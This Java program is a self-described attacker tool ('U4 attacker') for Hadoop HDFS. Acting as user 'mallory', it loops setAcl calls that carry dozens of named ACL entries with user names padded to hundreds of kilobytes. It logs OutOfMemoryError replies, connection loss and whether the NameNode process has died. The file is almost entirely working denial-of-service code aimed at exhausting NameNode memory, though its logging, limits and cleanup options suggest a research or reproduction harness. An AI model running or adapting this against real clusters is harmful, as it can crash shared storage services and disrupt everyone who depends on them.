import java.io.File;
import java.net.URI;
import java.util.*;
import java.util.concurrent.atomic.*;
import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.fs.FileSystem;
import org.apache.hadoop.fs.Path;
import org.apache.hadoop.fs.permission.*;
import org.apache.hadoop.hdfs.DFSClient;
import org.apache.hadoop.hdfs.DistributedFileSystem;
import org.apache.hadoop.hdfs.protocol.proto.AclProtos.SetAclRequestProto;
import org.apache.hadoop.hdfs.protocolPB.PBHelperClient;
import org.apache.hadoop.ipc.RemoteException;

/** U4 attacker (design §2.5): setAcl(dir, spec) loops as HADOOP_USER_NAME (mallory).
 *  spec = user::rwx, NAMED x user:<name>:r-x, group::r-x, other::r-x, and the same in the default scope
 *  (NAMED x default:user:<name>:r-x). Names: "m" + 6-digit call index + "e" + 2-digit entry index
 *  [+ "t" + thread digit when --threads > 1] padded with 'a' to --len characters.
 *  Options: --uri --dir (base; thread t uses <dir> when threads == 1, else <dir><t>) --len 786432 --named 28
 *  --mode fresh|same --calls N --start S (index of the first call; same mode uses S for every call)
 *  --gap 1 (s) --after-oom 5 --threads 1 --mkdir (create the dir(s) first) --check (getAclStatus after call 1 and at the end)
 *  --remove (removeAcl + delete -r of the dir(s) after the calls) --nnpid <pid> (stop when the NameNode is gone)
 *  --duration <s> (0 = none) --maxser 52000000 --logevery 1 (per-thread OK-line interval)
 *  One JSON line per call (OK lines every --logevery calls per thread), "prog" lines every 10 s, a "done" line. */
public class AclNames {
  static Map<String, String> a = new HashMap<>();
  static String opt(String k, String d) { return a.getOrDefault(k, d); }
  static boolean flag(String k) { return a.containsKey(k); }
  static String js(String s) { return s.replace("\\", "\\\\").replace("\"", "\\\"").replaceAll("[\\x00-\\x1f]", " "); }
  static synchronized void out(String s) { System.out.println(s); System.out.flush(); }

  static int len, named, threads, afterOom, logEvery; static double gap; static long maxSer, deadline;
  static boolean fresh; static String nnpid;
  static final AtomicInteger firstOomGlobal = new AtomicInteger(-1);   // global call count at first OOM/conn loss
  static final AtomicInteger callsGlobal = new AtomicInteger(0), okGlobal = new AtomicInteger(0), errGlobal = new AtomicInteger(0);
  static final AtomicInteger oomReplies = new AtomicInteger(0), connErr = new AtomicInteger(0);
  static final AtomicBoolean stop = new AtomicBoolean(false);
  static volatile String stopReason = "";

  static boolean nnAlive() { return nnpid == null || new File("/proc/" + nnpid).exists(); }

  static String name(char[] tmpl, int n, int j, int t) {
    String p = String.format("m%06de%02d", n, j) + (threads > 1 ? "t" + t : "");
    for (int k = 0; k < p.length(); k++) tmpl[k] = p.charAt(k);
    return new String(tmpl);
  }
  static List<AclEntry> spec(char[] tmpl, int n, int t) {
    List<AclEntry> s = new ArrayList<>();
    s.add(e(AclEntryScope.ACCESS, AclEntryType.USER, null, FsAction.ALL));
    for (int j = 0; j < named; j++) s.add(e(AclEntryScope.ACCESS, AclEntryType.USER, name(tmpl, n, j, t), FsAction.READ_EXECUTE));
    s.add(e(AclEntryScope.ACCESS, AclEntryType.GROUP, null, FsAction.READ_EXECUTE));
    s.add(e(AclEntryScope.ACCESS, AclEntryType.OTHER, null, FsAction.READ_EXECUTE));
    s.add(e(AclEntryScope.DEFAULT, AclEntryType.USER, null, FsAction.ALL));
    for (int j = named; j < 2 * named; j++) s.add(e(AclEntryScope.DEFAULT, AclEntryType.USER, name(tmpl, n, j, t), FsAction.READ_EXECUTE));
    s.add(e(AclEntryScope.DEFAULT, AclEntryType.GROUP, null, FsAction.READ_EXECUTE));
    s.add(e(AclEntryScope.DEFAULT, AclEntryType.OTHER, null, FsAction.READ_EXECUTE));
    return s;
  }
  static AclEntry e(AclEntryScope sc, AclEntryType ty, String nm, FsAction p) {
    AclEntry.Builder b = new AclEntry.Builder().setScope(sc).setType(ty).setPermission(p);
    if (nm != null) b.setName(nm);
    return b.build();
  }
  static String check(DFSClient c, String dir, String tag) {
    try {
      AclStatus st = c.getAclStatus(dir);
      int acc = 0, def = 0; TreeMap<Integer, Integer> lens = new TreeMap<>();
      for (AclEntry x : st.getEntries()) if (x.getName() != null) {
        if (x.getScope() == AclEntryScope.ACCESS) acc++; else def++;
        lens.merge(x.getName().length(), 1, Integer::sum);
      }
      return "{\"check\":\"" + tag + "\",\"dir\":\"" + dir + "\",\"entries\":" + st.getEntries().size() + ",\"namedAccess\":" + acc
          + ",\"namedDefault\":" + def + ",\"nameLengths\":\"" + lens + "\"}";
    } catch (Throwable t) { return "{\"check\":\"" + tag + "\",\"dir\":\"" + dir + "\",\"err\":\"" + js(String.valueOf(t)).substring(0, Math.min(200, js(String.valueOf(t)).length())) + "\"}"; }
  }

  static void worker(DFSClient c, String dir, int t, int calls, int start) {
    char[] tmpl = new char[len]; Arrays.fill(tmpl, 'a');
    long ser = -1;
    for (int i = 1; i <= calls && !stop.get(); i++) {
      if (deadline > 0 && System.currentTimeMillis() > deadline) { stop.set(true); stopReason = "duration"; break; }
      int n = fresh ? start + i - 1 : start;
      List<AclEntry> s = spec(tmpl, n, t);
      if (ser < 0 || threads == 1) {
        ser = SetAclRequestProto.newBuilder().setSrc(dir).addAllAclSpec(PBHelperClient.convertAclEntryProto(s)).build().getSerializedSize();
        if (ser > maxSer) { out("{\"refuse\":true,\"ser\":" + ser + "}"); stop.set(true); stopReason = "refuse"; return; }
      }
      long t0 = System.currentTimeMillis(); String cls, msg = "";
      try { c.setAcl(dir, s); cls = "OK"; }
      catch (RemoteException re) { cls = re.getClassName(); msg = String.valueOf(re.getMessage()); }
      catch (Throwable x) { cls = x.getClass().getName(); msg = String.valueOf(x.getMessage()); }
      long t1 = System.currentTimeMillis();
      int g = callsGlobal.incrementAndGet();
      boolean ok = cls.equals("OK");
      boolean oom = cls.contains("OutOfMemoryError") || msg.contains("OutOfMemoryError");
      boolean conn = !ok && !oom && (cls.contains("ConnectException") || cls.contains("EOFException") || cls.contains("SocketException")
          || cls.contains("SocketTimeout") || msg.contains("Connection reset") || msg.contains("Connection refused") || msg.contains("closed"));
      if (ok) okGlobal.incrementAndGet(); else errGlobal.incrementAndGet();
      if (oom) oomReplies.incrementAndGet();
      if (conn) connErr.incrementAndGet();
      if ((oom || conn) ) firstOomGlobal.compareAndSet(-1, g);
      if (!ok || threads == 1 || i % logEvery == 0) {
        if (msg.length() > 200) msg = msg.substring(0, 200);
        out("{\"i\":" + i + ",\"n\":" + n + ",\"t\":" + t + ",\"g\":" + g + ",\"send\":" + t0 + ",\"reply\":" + t1 + ",\"ms\":" + (t1 - t0)
            + ",\"ser\":" + ser + ",\"L\":" + len + ",\"cls\":\"" + js(cls) + "\",\"oom\":" + oom + ",\"conn\":" + conn + ",\"msg\":\"" + js(msg) + "\"}");
      }
      if (threads == 1 && i == 1 && flag("--check")) out(check(c, dir, "after-call-1"));
      if (cls.contains("IllegalStateException") && msg.contains("serial number map is full")) { stop.set(true); stopReason = "map-full"; }
      int f = firstOomGlobal.get();
      if (f > 0 && g - f >= afterOom) { stop.set(true); stopReason = "after-oom"; }
      if (!ok && !nnAlive()) { stop.set(true); stopReason = "nn-gone"; }
      if (gap > 0) try { Thread.sleep((long) (gap * 1000)); } catch (InterruptedException ie) { return; }
    }
  }

  public static void main(String[] args) throws Exception {
    for (int i = 0; i < args.length; i++) {
      if (!args[i].startsWith("--")) continue;
      if (i + 1 < args.length && !args[i + 1].startsWith("--")) { a.put(args[i], args[i + 1]); i++; } else a.put(args[i], "1");
    }
    String uri = opt("--uri", null), dir = opt("--dir", "/user/mallory/d");
    len = Integer.parseInt(opt("--len", "786432")); named = Integer.parseInt(opt("--named", "28"));
    fresh = !opt("--mode", "fresh").equals("same");
    int calls = Integer.parseInt(opt("--calls", "1")), start = Integer.parseInt(opt("--start", "0"));
    gap = Double.parseDouble(opt("--gap", "1")); afterOom = Integer.parseInt(opt("--after-oom", "5"));
    threads = Integer.parseInt(opt("--threads", "1")); logEvery = Integer.parseInt(opt("--logevery", "1"));
    maxSer = Long.parseLong(opt("--maxser", "52000000")); nnpid = opt("--nnpid", null);
    long dur = Long.parseLong(opt("--duration", "0")); deadline = dur > 0 ? System.currentTimeMillis() + dur * 1000 : 0;
    Configuration conf = new Configuration();
    conf.setInt("ipc.client.rpc-timeout.ms", 600000);
    DistributedFileSystem dfs = (DistributedFileSystem) FileSystem.get(new URI(uri), conf);
    DFSClient c = dfs.getClient();
    String[] dirs = new String[threads];
    for (int t = 0; t < threads; t++) dirs[t] = threads == 1 ? dir : dir + t;
    out("{\"start\":" + System.currentTimeMillis() + ",\"args\":\"" + js(String.join(" ", args)) + "\"}");
    if (flag("--mkdir")) for (String d : dirs) { boolean ok = dfs.mkdirs(new Path(d)); out("{\"mkdir\":\"" + d + "\",\"ok\":" + ok + "}"); }
    if (calls > 0) {
      List<Thread> ts = new ArrayList<>();
      for (int t = 0; t < threads; t++) {
        final int tt = t; final String d = dirs[t];
        Thread th = new Thread(() -> worker(c, d, tt, calls, start), "atk-" + t); th.start(); ts.add(th);
      }
      Thread prog = new Thread(() -> {
        while (!stop.get()) {
          try { Thread.sleep(10000); } catch (InterruptedException ie) { return; }
          out("{\"prog\":" + System.currentTimeMillis() + ",\"calls\":" + callsGlobal.get() + ",\"ok\":" + okGlobal.get() + ",\"err\":" + errGlobal.get()
              + ",\"namesSent\":" + (long) okGlobal.get() * 2 * named + "}");
        }
      }, "prog"); prog.setDaemon(true); prog.start();
      for (Thread th : ts) th.join();
      stop.set(true);
    }
    if (flag("--check")) for (String d : dirs) out(check(c, d, "end"));
    if (flag("--remove")) for (String d : dirs) {
      String r1, r2;
      try { c.removeAcl(d); r1 = "OK"; } catch (Throwable x) { r1 = js(String.valueOf(x)); }
      try { r2 = String.valueOf(dfs.delete(new Path(d), true)); } catch (Throwable x) { r2 = js(String.valueOf(x)); }
      out("{\"remove\":\"" + d + "\",\"removeAcl\":\"" + r1 + "\",\"delete\":\"" + r2 + "\",\"at\":" + System.currentTimeMillis() + "}");
    }
    out("{\"done\":true,\"calls\":" + callsGlobal.get() + ",\"ok\":" + okGlobal.get() + ",\"err\":" + errGlobal.get() + ",\"oomReplies\":" + oomReplies.get()
        + ",\"connErr\":" + connErr.get() + ",\"firstOomG\":" + firstOomGlobal.get() + ",\"stop\":\"" + stopReason + "\",\"at\":" + System.currentTimeMillis() + "}");
    System.exit(0);
  }
}
